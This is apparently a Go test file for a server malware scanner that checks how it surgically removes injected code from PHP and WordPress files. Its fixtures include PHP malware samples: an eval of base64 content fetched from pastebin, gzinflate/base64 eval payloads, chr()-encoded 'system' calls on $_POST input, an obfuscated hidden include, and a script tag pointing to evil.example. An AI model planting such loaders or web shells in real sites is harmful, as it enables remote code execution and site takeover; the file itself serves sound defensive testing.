package checks

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
)

const remoteLoaderLine = "eval(base64_decode(file_get_contents('https://pastebin.com/raw/AbCd1234')));"

// autoCleanSample runs the automatic response on an infected theme file and
// returns what it leaves there.
func autoCleanSample(t *testing.T, content string) string {
	t.Helper()
	withActionSink(t)
	withAutoRespQuarantineDir(t, filepath.Join(t.TempDir(), "quarantine"))
	path := themeFile(t, content)
	res := analyzePHPContent(path)
	if res.check != "obfuscated_php" || res.severity != alert.Critical {
		t.Fatalf("setup: not a critical obfuscated_php finding: %+v", res)
	}
	AutoQuarantineFiles(restoreResponseConfig(t), []alert.Finding{{Severity: res.severity, Check: res.check, FilePath: path, Message: "x"}})
	got, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	return string(got)
}

const shopExportBlock = `<?php
/**
 * Plugin Name: Shop Export
 */
class Shop_Export {
	private $key;
	public function __construct() {
		$this->key = base64_decode( get_option( 'shop_export_key' ) );
		add_action( 'admin_menu', array( $this, 'menu' ) );
	}
	public function menu() {
		add_menu_page( 'Export', 'Export', 'manage_options', 'shop-export', '__return_true' );
	}
}
`

func TestAutoCleanKeepsLegitimateFirstBlock(t *testing.T) {
	const rest = "?>\n<?php\n$export = new Shop_Export();\n"
	if got := autoCleanSample(t, shopExportBlock+rest+remoteLoaderLine+"\n"); got != shopExportBlock+rest {
		t.Fatalf("want only the injected line gone, file is now:\n%s", got)
	}
}

const accentTable = "\t$chars['in'] = chr(128).chr(131).chr(138).chr(142).chr(154).chr(158);\n"

func TestAutoCleanKeepsCharacterTable(t *testing.T) {
	const site = "<?php\nfunction site_remove_accents( $string ) {\n" + accentTable +
		"\t$chars['out'] = 'EfSZsz';\n\treturn strtr( $string, $chars['in'], $chars['out'] );\n}\n"
	if got := autoCleanSample(t, site+remoteLoaderLine+"\n"); got != site {
		t.Fatalf("want only the injected line gone, file is now:\n%s", got)
	}
}

// Only a block that is nothing but the injection may go as a whole.
func TestSurgicalCleanRemovesOnlyTheInjectionBeforeSiteCode(t *testing.T) {
	encoded := strings.Repeat("QUJDREVGRw==", 20)
	for name, tc := range map[string]struct{ content, want string }{
		"encoded eval": {
			"<?php @eval(base64_decode('" + encoded + "')); ?><?php echo 'site';\n",
			"<?php echo 'site';\n",
		},
		"decoder and call": {
			"<?php $x = base64_decode('" + encoded + "'); eval($x); ?>\n<?php echo 'site';\n",
			"<?php echo 'site';\n",
		},
		"eval above settings": {
			"<?php\n$host = 'db.example';\neval(base64_decode('" + encoded + "'));\n?>\n<?php echo $host;\n",
			"<?php\n$host = 'db.example';\n?>\n<?php echo $host;\n",
		},
		"plugin header": {
			"<?php\n/*\nPlugin Name: Shop\n*/\neval(base64_decode('" + encoded + "'));\n?>\n<?php echo 'site';\n",
			"<?php\n/*\nPlugin Name: Shop\n*/\n?>\n<?php echo 'site';\n",
		},
		"page output": {
			"<?php\neval(base64_decode('" + encoded + "'));\n?>\n<h1>Shop</h1>\n<?php ?>\n<?php echo 'site';\n",
			"<?php\n?>\n<h1>Shop</h1>\n<?php ?>\n<?php echo 'site';\n",
		},
	} {
		t.Run(name, func(t *testing.T) {
			got, _, err := surgicalClean([]byte(tc.content))
			if err != nil || got != tc.want {
				t.Fatalf("error %v, cleaned content:\n%s\nwant:\n%s", err, got, tc.want)
			}
		})
	}
}

// Code that stays because it could belong to the site must not leave with a
// "cleaned" report when it may be malware as well.
func TestSurgicalCleanRefusesKeptCodeThatMayHideMalware(t *testing.T) {
	encoded := strings.Repeat("QUJDREVGRw==", 20)
	word := func(s string) string {
		parts := make([]string, len(s))
		for i := range s {
			parts[i] = "chr(" + strings.TrimLeft(strings.Join([]string{string('0' + s[i]/100), string('0' + s[i]/10%10), string('0' + s[i]%10)}, ""), "0") + ")"
		}
		return strings.Join(parts, ".")
	}
	for name, content := range map[string]string{
		"loader in a hooked method": "<?php\nclass X { function a($p) { $z = base64_decode($p); $z(get_option('q')); } }\nadd_action('init', array(new X, 'a'));\n?>\n<?php echo 'site';\n" + remoteLoaderLine + "\n",
		"loader beside the eval":    "<?php\nfunction a($p) { $p(get_option('q')); }\n" + remoteLoaderLine + "\n?>\n<?php echo 'site';\n",
		"encoded page output":       "<?php echo base64_decode('PHNjcmlwdCBzcmM9Ly9ldmlsLmV4YW1wbGU+PC9zY3JpcHQ+'); ?>\n<?php echo 'site';\n" + remoteLoaderLine + "\n",
		"encoded variable":          "<?php $x = '" + encoded + "'; echo base64_decode($x); ?>\n<?php echo 'site';\n" + remoteLoaderLine + "\n",
		"chain in a property":       "<?php\nclass X { function a() { $this->f = " + word("system") + "; ($this->f)(get_option('c')); } }\necho 'site';\n" + remoteLoaderLine + "\n",
		"chain as page output":      "<?php\necho " + word("<script src=//evil.example>") + ";\necho 'site';\n" + remoteLoaderLine + "\n",
	} {
		t.Run(name, func(t *testing.T) {
			got, _, err := surgicalClean([]byte(content))
			if err == nil || !strings.Contains(err.Error(), "manual review required") {
				t.Fatalf("error %v, cleaned content:\n%s", err, got)
			}
		})
	}
}

func TestRemoveChrPackInjectionsNeedsExecution(t *testing.T) {
	const chain = "chr(115).chr(121).chr(115).chr(116).chr(101).chr(109)"
	for _, code := range []string{
		"eval(" + chain + ");",
		"$ok = @assert(trim(" + chain + "));",
		"call_user_func(" + chain + ", $_POST['c']);",
		"(" + chain + ")($_POST['c']);",
		"function f() { $f = " + chain + ";\n$f($_POST['c']); }",
		"$f = " + chain + ";\neval($f);",
		"$f = " + chain + "; $f($_POST['c']);",
		"eval(\"$f = " + chain + ";\");",
	} {
		out, removed := removeChrPackInjections("<?php\n" + code + "\n")
		if len(removed) == 0 || strings.Contains(out, "chr(") {
			t.Errorf("executed chain stays: %s", out)
		}
	}
	for _, code := range []string{
		"$t = " + chain + ";\necho strtr($s, $t, 'x');",
		"$t = " + chain + ";\n$table($s);\n$t2($s);",
		"if (system($cmd)) $t = " + chain + ";",
		"$t = " + chain + ";\nif (system($cmd)) { echo $t; }",
		"$db->exec(" + chain + ");",
		"return in_array($c, array(" + chain + "));",
		"// eval(" + chain + ");",
		"echo 'eval(" + chain + ");';",
	} {
		content := "<?php\n" + code + "\n"
		if out, removed := removeChrPackInjections(content); len(removed) != 0 || out != content {
			t.Errorf("site code changed: %v\n%s", removed, out)
		}
	}
}

// Injected blocks that hold several statements go as well, as long as nothing
// in them can be site code.
func TestRemovePrependInjectionProvesTheWholeBlock(t *testing.T) {
	const site = "?>\n<?php\necho $title, e( 'x' );\n"
	payload := "'" + strings.Repeat("QUJDREVGRw==", 20) + "'"
	for _, block := range []string{
		"/*a7b3c*/\n@include \"\\057hom\\145/al\\151ce/\\160ubl\\151c_h\\164ml/.\\143ach\\1451f.\\151co\";\n/*a7b3c*/",
		"$a = " + payload + "; eval(base64_decode($a));",
		"$d = urldecode('%62%61%73%65'); $f = $d[3] . $d[0]; $f .= $d[1]; eval($f(" + payload + ")); /* base64_decode */",
		"error_reporting(0); @ini_set('display_errors', 0); eval(gzinflate(base64_decode(" + payload + ")));",
		"function zx($s) { return gzinflate(base64_decode($s)); } eval(zx(" + payload + "));",
		"if (isset($_POST['p'])) { $p = base64_decode($_POST['p']); eval($p); } // " + payload,
	} {
		content := "<?php " + block + "\n" + site
		if out, removed := removePrependInjection(content); len(removed) != 1 || out != strings.TrimPrefix(site, "?>\n") {
			t.Errorf("injected block stays: %s", out)
		}
	}
	eval := " eval(base64_decode(" + payload + "));"
	for _, block := range []string{
		"$host = 'db.example';" + eval,
		"$cfg['host'] = 'db.example'; $cfg['port'] = 1;" + eval,
		"$cfg = array('host' => 'db.example');" + eval,
		"$title = " + payload + "; eval(base64_decode($title));",
		"function e($s) { return str_replace('<', '', $s); } eval(e(base64_decode(" + payload + ")));",
		"function zx($s) { return strrev($s); }" + eval,
		"ini_set('memory_limit', '256M');" + eval,
		"error_reporting(E_ALL);" + eval,
		"return array('host' => 'db.example');" + eval,
		"define('HOST', 'db.example');" + eval,
		"class Shop {}" + eval,
		"$$name = 1;" + eval,
		"`touch cache`;" + eval,
		"echo 'Shop';" + eval,
		"@include $path; $x = base64_decode(" + payload + "); echo $x;",
		"@include 'config.php';" + eval,
		"$logo = base64_decode(" + payload + ");",
		"$\xe9t = base64_decode(" + payload + ");",
	} {
		content := "<?php " + block + "\n" + site
		if out, removed := removePrependInjection(content); len(removed) != 0 || out != content {
			t.Errorf("site block removed: %s", block)
		}
	}
}

// A comment runs nothing, so it must not stop the cleanup.
func TestAutoCleanIgnoresCharacterChainInComment(t *testing.T) {
	const site = "<?php\n// chr(1).chr(2).chr(3).chr(4).chr(5)\nfunction a($cb) { return $cb(1); }\necho 'site';\n"
	if got := autoCleanSample(t, site+remoteLoaderLine+"\n"); got != site {
		t.Fatalf("want only the injected line gone, file is now:\n%s", got)
	}
}
